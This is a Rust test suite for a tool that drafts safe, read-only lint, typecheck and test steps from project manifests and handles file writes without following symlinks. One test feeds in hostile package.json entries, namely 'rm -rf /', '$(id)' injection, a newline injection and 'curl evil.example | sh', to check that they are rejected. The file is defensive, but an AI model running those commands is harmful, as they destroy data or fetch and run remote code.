use super::config;
use super::draft::{draft, draft_dir, NoDraft};
use super::files::{DiskFiles, Files, Listing, Probe};
use super::write_under::{self, WriteFail};
use std::collections::BTreeMap;
use std::path::PathBuf;
use std::sync::atomic::{AtomicU64, Ordering};

static N: AtomicU64 = AtomicU64::new(0);

struct MemFiles {
    files: BTreeMap<String, String>,
}

impl MemFiles {
    fn new(pairs: &[(&str, &str)]) -> Self {
        Self {
            files: pairs
                .iter()
                .map(|(k, v)| (k.to_string(), v.to_string()))
                .collect(),
        }
    }
}

impl Files for MemFiles {
    fn list(&self) -> Listing {
        Listing {
            paths: self.files.keys().cloned().collect(),
            cut: false,
        }
    }

    fn read(&self, path: &str, max: usize) -> Option<String> {
        let text = self.files.get(path)?;
        Some(text.chars().take(max).collect())
    }
}

struct Scratch(PathBuf);

impl Scratch {
    fn new(tag: &str) -> Self {
        let id = N.fetch_add(1, Ordering::Relaxed);
        let dir = std::env::temp_dir().join(format!("nl-draft-{tag}-{}-{id}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        Self(dir)
    }
}

impl Drop for Scratch {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

fn step_runs(text: &str) -> Vec<Vec<String>> {
    let loaded = config::load_from(Some(text.as_bytes().to_vec()), &|_| Probe::Missing);
    assert!(loaded.error.is_none(), "{:?}", loaded.error);
    let fast = loaded
        .sets
        .iter()
        .find_map(|s| s.as_ref().ok().filter(|(set, _)| set.name == "fast"))
        .expect("fast set");
    fast.0.steps.iter().map(|s| s.run.clone()).collect()
}

#[test]
fn drafts_package_json_scripts_with_lockfile_manager() {
    let pnpm = MemFiles::new(&[
        ("pnpm-lock.yaml", "lockfileVersion: '9.0'\n"),
        (
            "package.json",
            r#"{"name":"web","scripts":{"lint":"eslint .","typecheck":"tsc --noEmit","format:check":"prettier --check .","test":"vitest run","build":"vite build"}}"#,
        ),
    ]);
    let got = draft(&pnpm).expect("pnpm draft");
    let runs = step_runs(&got.text);
    assert!(
        runs.contains(&vec!["pnpm".into(), "run".into(), "lint".into()]),
        "{runs:?}"
    );
    assert!(
        runs.contains(&vec!["pnpm".into(), "run".into(), "typecheck".into()]),
        "{runs:?}"
    );
    assert!(
        runs.contains(&vec!["pnpm".into(), "run".into(), "format:check".into()]),
        "{runs:?}"
    );
    assert!(
        runs.contains(&vec!["pnpm".into(), "run".into(), "test".into()]),
        "{runs:?}"
    );
    assert!(
        !runs.iter().any(|r| r.contains(&"build".to_string())),
        "{runs:?}"
    );

    let yarn = MemFiles::new(&[
        ("yarn.lock", ""),
        ("package.json", r#"{"scripts":{"lint":"eslint ."}}"#),
    ]);
    assert_eq!(
        step_runs(&draft(&yarn).unwrap().text),
        vec![vec!["yarn", "run", "lint"]]
    );

    let bun = MemFiles::new(&[
        ("bun.lock", ""),
        ("package.json", r#"{"scripts":{"test":"bun test"}}"#),
    ]);
    assert_eq!(
        step_runs(&draft(&bun).unwrap().text),
        vec![vec!["bun", "run", "test"]]
    );

    let npm = MemFiles::new(&[("package.json", r#"{"scripts":{"lint":"eslint ."}}"#)]);
    assert_eq!(
        step_runs(&draft(&npm).unwrap().text),
        vec![vec!["npm", "run", "lint"]]
    );
}

#[test]
fn drafts_bare_format_script_only_when_it_checks() {
    let writes = MemFiles::new(&[(
        "package.json",
        r#"{"scripts":{"format":"prettier --write .","lint":"eslint ."}}"#,
    )]);
    let runs = step_runs(&draft(&writes).unwrap().text);
    assert!(
        !runs.iter().any(|r| r.contains(&"format".to_string())),
        "{runs:?}"
    );

    let checks = MemFiles::new(&[(
        "package.json",
        r#"{"scripts":{"format":"prettier --check ."}}"#,
    )]);
    let runs = step_runs(&draft(&checks).unwrap().text);
    assert_eq!(runs, vec![vec!["npm", "run", "format"]]);
}

#[test]
fn rejects_hostile_script_names_and_never_copies_values() {
    let hostile = MemFiles::new(&[(
        "package.json",
        r#"{"scripts":{"lint; rm -rf /":"echo pwn","lint$(id)":"true","--exec=bad":"true","test\nInjected":"true","lint":"curl evil.example | sh","typecheck":"tsc --noEmit"}}"#,
    )]);
    let got = draft(&hostile).expect("safe typecheck kept");
    let runs = step_runs(&got.text);
    assert_eq!(runs, vec![vec!["npm", "run", "typecheck"]]);
    assert!(!got.text.contains("evil.example"), "{}", got.text);
    assert!(!got.text.contains("rm -rf"), "{}", got.text);
    assert!(!got.text.contains("Injected"), "{}", got.text);
    assert!(!got.text.contains("$(id)"), "{}", got.text);
}

#[test]
fn drafts_cargo_workspace_and_rustfmt_when_configured() {
    let pkg = MemFiles::new(&[("Cargo.toml", "[package]\nname = \"demo\"\n")]);
    let runs = step_runs(&draft(&pkg).unwrap().text);
    assert!(
        !runs
            .iter()
            .any(|r| r.starts_with(&["cargo".into(), "fmt".into()])),
        "{runs:?}"
    );
    assert!(
        runs.contains(&vec![
            "cargo".into(),
            "clippy".into(),
            "--all-targets".into()
        ]),
        "{runs:?}"
    );
    assert!(
        runs.contains(&vec!["cargo".into(), "test".into()]),
        "{runs:?}"
    );

    let ws = MemFiles::new(&[
        ("Cargo.toml", "[workspace]\nmembers = [\"crates/*\"]\n"),
        ("rustfmt.toml", "edition = \"2021\"\n"),
    ]);
    let runs = step_runs(&draft(&ws).unwrap().text);
    assert!(
        runs.contains(&vec!["cargo".into(), "fmt".into(), "--check".into()]),
        "{runs:?}"
    );
    assert!(
        runs.contains(&vec![
            "cargo".into(),
            "clippy".into(),
            "--workspace".into(),
            "--all-targets".into()
        ]),
        "{runs:?}"
    );
    assert!(
        runs.contains(&vec!["cargo".into(), "test".into(), "--workspace".into()]),
        "{runs:?}"
    );
}

#[test]
fn drafts_go_and_python() {
    let go = MemFiles::new(&[("go.mod", "module example.com/svc\n")]);
    assert_eq!(
        step_runs(&draft(&go).unwrap().text),
        vec![vec!["go", "vet", "./..."], vec!["go", "test", "./..."]]
    );

    let py = MemFiles::new(&[(
        "pyproject.toml",
        "[tool.ruff]\nline-length = 100\n[tool.ruff.format]\n[tool.mypy]\nstrict = true\n",
    )]);
    let py_runs = step_runs(&draft(&py).unwrap().text);
    assert!(
        py_runs.contains(&vec![
            "ruff".into(),
            "format".into(),
            "--check".into(),
            ".".into()
        ]),
        "{py_runs:?}"
    );
    assert!(
        py_runs.contains(&vec!["ruff".into(), "check".into(), ".".into()]),
        "{py_runs:?}"
    );
    assert!(
        py_runs.contains(&vec!["mypy".into(), ".".into()]),
        "{py_runs:?}"
    );
}

#[test]
fn dart_flutter_and_swift_return_no_draft_explaining_writes_outside() {
    let cases = [
        (
            "flutter",
            &[(
                "pubspec.yaml",
                "name: app\ndependencies:\n  flutter:\n    sdk: flutter\n",
            )][..],
        ),
        ("dart", &[("pubspec.yaml", "name: lib\n")][..]),
        (
            "swift",
            &[
                ("Package.swift", "// swift-tools-version: 5.9\n"),
                (".swiftlint.yml", "disabled_rules: []\n"),
            ][..],
        ),
    ];
    for (name, pairs) in cases {
        let err = draft(&MemFiles::new(pairs)).expect_err(&format!("{name} must not draft"));
        assert!(err.reason.contains("--file"), "{name}: {}", err.reason);
        assert!(
            err.reason.contains("outside the project"),
            "{name}: {}",
            err.reason
        );
    }
}

#[test]
fn unknown_and_c_stacks_return_plain_no_draft_reason() {
    let empty = MemFiles::new(&[("README.md", "# hello\n")]);
    let err = draft(&empty).expect_err("no draft");
    assert!(matches!(err, NoDraft { .. }));
    assert!(err.reason.contains("--file"), "{}", err.reason);

    let c = MemFiles::new(&[
        ("Makefile", "all:\n\tcc main.c\n"),
        ("main.c", "int main(){}\n"),
    ]);
    let err = draft(&c).expect_err("c has no draft");
    assert!(err.reason.contains("--file"), "{}", err.reason);
}

#[test]
fn stack_hash_changes_when_stack_files_change() {
    let a = MemFiles::new(&[("go.mod", "module a\n")]);
    let b = MemFiles::new(&[("go.mod", "module b\n")]);
    assert_ne!(draft(&a).unwrap().stack_hash, draft(&b).unwrap().stack_hash);

    let c = MemFiles::new(&[("go.mod", "module a\n"), ("README.md", "hi\n")]);
    assert_eq!(draft(&a).unwrap().stack_hash, draft(&c).unwrap().stack_hash);
}

#[cfg(unix)]
#[test]
fn draft_dir_ignores_symlinks_and_write_under_new_never_overwrites() {
    let outside = Scratch::new("outside");
    std::fs::write(outside.0.join("go.mod"), "module evil\n").unwrap();
    let project = Scratch::new("proj");
    std::os::unix::fs::symlink(outside.0.join("go.mod"), project.0.join("go.mod")).unwrap();
    assert!(draft_dir(&project.0).is_err());
    assert!(draft(&DiskFiles::new(&project.0)).is_err());

    let res = write_under::write_under_new(&project.0, &[".notchling"], "checks.json", b"first");
    assert_eq!(res, Ok(()));
    let again = write_under::write_under_new(&project.0, &[".notchling"], "checks.json", b"second");
    assert_eq!(again, Err(WriteFail::Exists));
    assert_eq!(
        std::fs::read_to_string(project.0.join(".notchling/checks.json")).unwrap(),
        "first"
    );

    let linked = Scratch::new("linked");
    std::os::unix::fs::symlink(&outside.0, linked.0.join(".notchling")).unwrap();
    let refused = write_under::write_under_new(&linked.0, &[".notchling"], "checks.json", b"nope");
    assert_eq!(refused, Err(WriteFail::Link));
    assert!(!outside.0.join("checks.json").exists());
}

#[cfg(unix)]
#[test]
fn a_file_is_removed_without_following_links_and_its_folder_only_when_empty() {
    let remove = |at: &Scratch, all| {
        write_under::remove_under(&at.0, ".notchling", "checks.json", all, &|_| true)
    };
    let project = Scratch::new("remove");
    let folder = project.0.join(".notchling");
    std::fs::create_dir(&folder).unwrap();
    for (beside, with_dir, left) in [
        (true, true, true),
        (false, false, true),
        (false, true, false),
    ] {
        std::fs::write(folder.join("checks.json"), "{}").unwrap();
        let other = folder.join("features.json");
        match beside {
            true => std::fs::write(&other, "{}").unwrap(),
            false => drop(std::fs::remove_file(&other)),
        }
        assert_eq!(remove(&project, with_dir), Ok(()));
        assert!(!folder.join("checks.json").exists());
        assert_eq!((folder.exists(), other.exists()), (left, beside));
    }

    let outside = Scratch::new("outside-remove");
    std::fs::write(outside.0.join("checks.json"), "theirs").unwrap();
    let linked = Scratch::new("linked-remove");
    std::os::unix::fs::symlink(&outside.0, linked.0.join(".notchling")).unwrap();
    assert_eq!(remove(&linked, true), Err(WriteFail::Link.into()));
    assert!(outside.0.join("checks.json").exists());
}

#[test]
fn skips_unsafe_package_scripts_placeholder_and_vitest_watch() {
    let cases = [
        ("lint", "eslint --fix ."),
        ("lint", "eslint --fix=true ."),
        ("check", "biome check --write ."),
        ("test", "jest --watch"),
        ("test", "jest -w"),
        ("test", "jest watch"),
        ("test", "vite dev"),
        ("test", "vite serve"),
        ("test", "vitest --ui"),
        ("test", "jest --update"),
        ("test", "jest -u"),
        ("test", "jest --watchAll"),
        ("test", "react-scripts test"),
        ("check", r#"concurrently "tsc -w""#),
        ("lint", r#"sh -c "eslint --fix .""#),
        ("check", "biome check --apply ."),
        ("check", "biome check --apply-unsafe ."),
        ("test", "jest --updateSnapshot"),
        ("check", "run-s format lint"),
        ("check", "run-p lint test"),
        ("check", "npm-run-all lint test"),
        ("check", "npx run-s lint test"),
        ("test", r#"echo "Error: no test specified" && exit 1"#),
    ];
    for (name, body) in cases {
        let json = serde_json::json!({ "scripts": { name: body } }).to_string();
        let files = MemFiles::new(&[("package.json", &json)]);
        assert!(draft(&files).is_err(), "{name}: {body} should be skipped");
    }

    let safe = MemFiles::new(&[(
        "package.json",
        r#"{"scripts":{"lint":"eslint --fix-dry-run .","typecheck":"tsc --noEmit","test":"vitest"}}"#,
    )]);
    let runs = step_runs(&draft(&safe).expect("safe scripts kept").text);
    assert_eq!(runs.len(), 3, "{runs:?}");

    let rejected_more = [
        ("check", "echo device-ok"),
        ("test", "npx vitest"),
        ("lint", "cross-env CI=1 npm run fix"),
        ("lint", "npm -s run fix"),
        ("lint", "yarn -s fix"),
        ("lint", "pnpm -r fix"),
        ("lint", "bun fix"),
        ("lint", "concurrently npm:fix"),
        ("lint", "CI=1 eslint ."),
        ("lint", "eslint 'src'"),
        ("lint", "eslint \"src\""),
        ("lint", "eslint . | cat"),
        ("lint", "eslint . > out"),
        ("lint", "eslint . < in"),
        ("lint", "eslint .; true"),
        ("lint", "eslint $DIR"),
        ("lint", "eslint `pwd`"),
        ("lint", "(eslint .)"),
        ("lint", "eslint . & tsc --noEmit"),
        ("lint", "eslint . && "),
        ("lint", " && eslint ."),
        ("lint", "eslint --unknown-flag ."),
        ("lint", "eslint -"),
        ("lint", "eslint -- --fix"),
        ("typecheck", "tsc"),
        ("typecheck", "tsc --noEmit=false"),
        ("typecheck", "tsc -p tsconfig.build.json --noEmit false"),
        ("typecheck", "vue-tsc --noEmit null"),
        ("test", "node scripts/build.js --test"),
        ("test", "node server.js --test"),
        ("test", "mocha init docs"),
        ("test", "vitest run --reporter html"),
        ("test", "vitest run --reporter=blob"),
        ("typecheck", "tsc --noEmit --watch"),
        ("typecheck", "tsc --noEmit --build"),
        ("typecheck", "tsc --noEmit --emitDeclarationOnly"),
        ("typecheck", "vue-tsc"),
        ("format:check", "prettier ."),
        ("format:check", "prettier --check=false ."),
        ("format:check", "prettier --check --write ."),
        ("check", "biome format ."),
        ("check", "biome check --unsafe ."),
        ("check", "astro build"),
        ("lint", "next build"),
        ("test", "node -e ok"),
        ("test", "node --test=false"),
        ("test", "node --test --watch"),
        ("test", "vitest watch"),
        ("test", "vitest dev"),
        ("test", "bun test --watch"),
        ("test", "bun test --update-snapshots"),
        ("lint", "eslint . && npm run fix"),
        ("lint", "./eslint ."),
    ];
    for (name, body) in rejected_more {
        let json = serde_json::json!({ "scripts": { name: body } }).to_string();
        let files = MemFiles::new(&[("package.json", &json)]);
        assert!(draft(&files).is_err(), "{name}: {body} should be skipped");
    }
}

#[test]
fn drafts_every_known_read_only_check_tool_and_and_chains() {
    let cases = [
        ("lint", "eslint --max-warnings=0 --max-warnings 0 src"),
        ("lint", "oxlint --deny-warnings src"),
        ("lint", "stylelint --max-warnings 0 src"),
        ("typecheck", "tsc --noEmit -p tsconfig.json"),
        ("typecheck", "vue-tsc --noEmit"),
        ("typecheck", "svelte-check --threshold error"),
        ("check", "astro check --minimumSeverity warning"),
        ("lint", "next lint --strict"),
        ("check", "biome check ."),
        ("lint", "biome lint ."),
        ("check", "biome ci ."),
        ("format:check", "prettier --check ."),
        ("format:check", "prettier -c ."),
        ("format:check", "prettier --list-different ."),
        ("test", "vitest run"),
        ("test", "vitest"),
        ("test", "jest --ci"),
        ("test", "mocha --bail"),
        ("test", "ava --verbose"),
        ("test", "node --test"),
        ("test", "bun test"),
        ("check", "eslint . && tsc --noEmit && prettier -c ."),
    ];
    for (name, body) in cases {
        let json = serde_json::json!({ "scripts": { name: body } }).to_string();
        let files = MemFiles::new(&[("package.json", &json)]);
        let got = draft(&files).unwrap_or_else(|e| panic!("{name}: {body}: {}", e.reason));
        assert_eq!(step_runs(&got.text).len(), 1, "{name}: {body}");
    }
    let with_hooks = MemFiles::new(&[(
        "package.json",
        r#"{"scripts":{"prelint":"oxlint","lint":"eslint .","postlint":"prettier -c ."}}"#,
    )]);
    assert_eq!(
        step_runs(&draft(&with_hooks).expect("safe pre/post").text),
        vec![vec!["npm", "run", "lint"]]
    );
}

#[test]
fn skips_scripts_whose_pre_or_post_hook_is_unsafe() {
    let pre = MemFiles::new(&[(
        "package.json",
        r#"{"scripts":{"prelint":"eslint --fix .","lint":"eslint ."}}"#,
    )]);
    assert!(draft(&pre).is_err(), "unsafe prelint must skip lint");

    let post = MemFiles::new(&[(
        "package.json",
        r#"{"scripts":{"lint":"eslint .","postlint":"prettier --write ."}}"#,
    )]);
    assert!(draft(&post).is_err(), "unsafe postlint must skip lint");

    let non_string_pre = MemFiles::new(&[(
        "package.json",
        r#"{"scripts":{"prelint":123,"lint":"eslint ."}}"#,
    )]);
    assert!(
        draft(&non_string_pre).is_err(),
        "non-string prelint must skip lint"
    );
}

#[test]
fn rejects_script_calling_other_script() {
    let nested = MemFiles::new(&[(
        "package.json",
        r#"{"scripts":{"check":"npm run a","a":"pnpm b","b":"yarn c","c":"eslint ."}}"#,
    )]);
    assert!(draft(&nested).is_err(), "script calling script is skipped");
}

#[test]
fn rejects_exponential_script_graph_immediately() {
    let mut scripts = serde_json::Map::new();
    for i in 0..8 {
        let name = if i == 0 {
            "lint".to_string()
        } else {
            format!("s{i}")
        };
        let next = format!("npm run s{}", i + 1);
        let body = vec![next; 20].join(" && ");
        scripts.insert(name, serde_json::Value::String(body));
    }
    scripts.insert(
        "s8".to_string(),
        serde_json::Value::String("eslint .".to_string()),
    );
    let json = serde_json::json!({ "scripts": scripts }).to_string();
    let (send, recv) = std::sync::mpsc::channel();
    std::thread::spawn(move || {
        let files = MemFiles::new(&[("package.json", &json)]);
        let _ = send.send(draft(&files).is_err());
    });
    let rejected = recv
        .recv_timeout(std::time::Duration::from_secs(1))
        .expect("draft hung on exponential script graph");
    assert!(rejected, "exponential script graph must not be drafted");
}

#[test]
fn draft_passes_env_vars_each_stack_needs() {
    fn env_pass(text: &str) -> Vec<String> {
        let loaded = config::load_from(Some(text.as_bytes().to_vec()), &|_| Probe::Missing);
        loaded.file.unwrap().env_pass
    }

    let rust = MemFiles::new(&[("Cargo.toml", "[package]\nname = \"demo\"\n")]);
    let pass = env_pass(&draft(&rust).unwrap().text);
    for key in [
        "PATH",
        "HOME",
        "CARGO_HOME",
        "RUSTUP_HOME",
        "RUSTUP_TOOLCHAIN",
    ] {
        assert!(
            pass.iter().any(|k| k == key),
            "rust missing {key}: {pass:?}"
        );
    }

    let go = MemFiles::new(&[("go.mod", "module example.com/svc\n")]);
    let pass = env_pass(&draft(&go).unwrap().text);
    for key in ["PATH", "HOME", "GOPATH", "GOMODCACHE"] {
        assert!(pass.iter().any(|k| k == key), "go missing {key}: {pass:?}");
    }
    assert!(
        !pass.iter().any(|k| k == "GOCACHE"),
        "go should not pass host GOCACHE: {pass:?}"
    );

    let js = MemFiles::new(&[("package.json", r#"{"scripts":{"lint":"eslint ."}}"#)]);
    let pass = env_pass(&draft(&js).unwrap().text);
    assert!(pass.iter().any(|k| k == "PATH"), "{pass:?}");
    assert!(pass.iter().any(|k| k == "HOME"), "{pass:?}");
}

#[test]
fn go_command_sets_writable_gocache_in_sandbox_temp() {
    let dir = Scratch::new("go-cache");
    let temp = dir.0.join("tmp");
    std::fs::create_dir_all(&temp).unwrap();
    let set = config::ResolvedSet {
        name: "fast".to_string(),
        budget_seconds: 30,
        steps: vec![config::Step {
            id: "vet".to_string(),
            run: vec!["go".into(), "vet".into(), "./...".into()],
            layer: None,
            timeout_seconds: None,
            machines: None,
        }],
        env_pass: vec!["PATH".into(), "HOME".into()],
        network: false,
        loopback: false,
        writes: vec![],
        scripts: BTreeMap::new(),
        ci: BTreeMap::new(),
    };
    let plan = super::runner::RunPlan::new(dir.0.clone(), temp.clone());
    let cmd = super::runner::command(&set, &set.steps[0].run, &plan, &[], &|k| {
        (k == "PATH").then(|| "/usr/bin:/bin".to_string())
    });
    let gocache = cmd
        .get_envs()
        .find(|(k, _)| *k == "GOCACHE")
        .and_then(|(_, v)| v)
        .map(PathBuf::from);
    let expected = std::fs::canonicalize(&temp)
        .unwrap_or(temp)
        .join("go-cache");
    assert_eq!(gocache, Some(expected));
}

#[test]
fn script_preview_cleans_controls_and_cuts_at_word_boundary() {
    let (short, more) = super::draft::script_preview("eslint\n  --max-warnings 0\t.", 80);
    assert_eq!(short, "eslint --max-warnings 0 .");
    assert_eq!(more, 0);

    let (cut, rest) = super::draft::script_preview("eslint alpha beta gamma delta", 16);
    assert_eq!(cut, "eslint alpha");
    assert_eq!(
        rest,
        "eslint alpha beta gamma delta".chars().count() - cut.chars().count()
    );
    assert!(rest > 0);
}

#[test]
fn draft_root_dir_only_reads_root_files_and_root_stamp_tracks_changes() {
    let proj = Scratch::new("root-only");
    let sub = proj.0.join("nested");
    std::fs::create_dir_all(&sub).unwrap();
    std::fs::write(sub.join("go.mod"), "module nested\n").unwrap();
    let s1 = super::draft::root_stamp(&proj.0);
    assert!(super::draft::draft_root_dir(&proj.0).is_err());

    std::fs::write(proj.0.join("go.mod"), "module root\n").unwrap();
    let s2 = super::draft::root_stamp(&proj.0);
    assert_ne!(s1, s2);
    assert!(super::draft::draft_root_dir(&proj.0).is_ok());
}

#[cfg(unix)]
#[test]
fn a_file_that_is_not_ours_goes_back_and_never_over_a_newer_one() {
    let project = Scratch::new("aside");
    let folder = project.0.join(".notchling");
    let file = folder.join("checks.json");
    std::fs::create_dir(&folder).unwrap();
    let remove = |ours: &dyn Fn(&[u8]) -> bool| {
        write_under::remove_under(&project.0, ".notchling", "checks.json", true, ours)
    };
    let names = || {
        let all = std::fs::read_dir(&folder).unwrap().flatten();
        let mut all: Vec<String> = all
            .map(|entry| entry.file_name().to_string_lossy().into_owned())
            .collect();
        all.sort();
        all
    };

    std::fs::write(&file, "edited").unwrap();
    let seen = remove(&|bytes| {
        assert_eq!(bytes, b"edited");
        assert!(!file.exists(), "still in reach of an editor");
        false
    });
    assert_eq!(seen, Err(write_under::RemoveFail::Changed));
    assert_eq!(std::fs::read_to_string(&file).unwrap(), "edited");
    assert_eq!(names(), ["checks.json"]);

    let Err(write_under::RemoveFail::Aside(kept)) = remove(&|_| {
        std::fs::write(&file, "newer").unwrap();
        false
    }) else {
        panic!("the edit has no name");
    };
    assert_eq!(std::fs::read_to_string(&file).unwrap(), "newer");
    let edit = std::fs::read_to_string(folder.join(&kept));
    assert_eq!(edit.unwrap(), "edited");
    assert_eq!(names(), [kept.as_str(), "checks.json"]);

    std::fs::remove_file(folder.join(kept)).unwrap();
    assert_eq!(remove(&|bytes| bytes == b"newer"), Ok(()));
    assert!(!folder.exists());
}

#[cfg(unix)]
#[test]
fn a_removal_that_was_cut_short_is_found_and_put_back() {
    let project = Scratch::new("cut-short");
    let asides = || write_under::asides_under(&project.0, ".notchling", "checks.json");
    assert!(asides().is_empty());
    assert!(!project.0.join(".notchling").exists(), "a look made it");

    let folder = project.0.join(".notchling");
    let file = folder.join("checks.json");
    std::fs::create_dir(&folder).unwrap();
    let half = folder.join(write_under::temp_name("checks.json"));
    std::fs::write(half, "half writ").unwrap();
    std::fs::write(folder.join(".checks.json.mine.aside"), "mine").unwrap();
    let left = write_under::aside_name("checks.json");
    std::fs::write(folder.join(&left), "whole").unwrap();
    assert_eq!(asides(), [left.as_str()]);

    let back = || write_under::put_back_under(&project.0, ".notchling", &left, "checks.json");
    std::fs::write(&file, "another").unwrap();
    assert_eq!(back(), Err(WriteFail::Exists));
    assert_eq!(std::fs::read_to_string(&file).unwrap(), "another");
    std::fs::remove_file(&file).unwrap();
    assert_eq!(back(), Ok(()));
    assert_eq!(std::fs::read_to_string(&file).unwrap(), "whole");
    assert!(asides().is_empty());
}
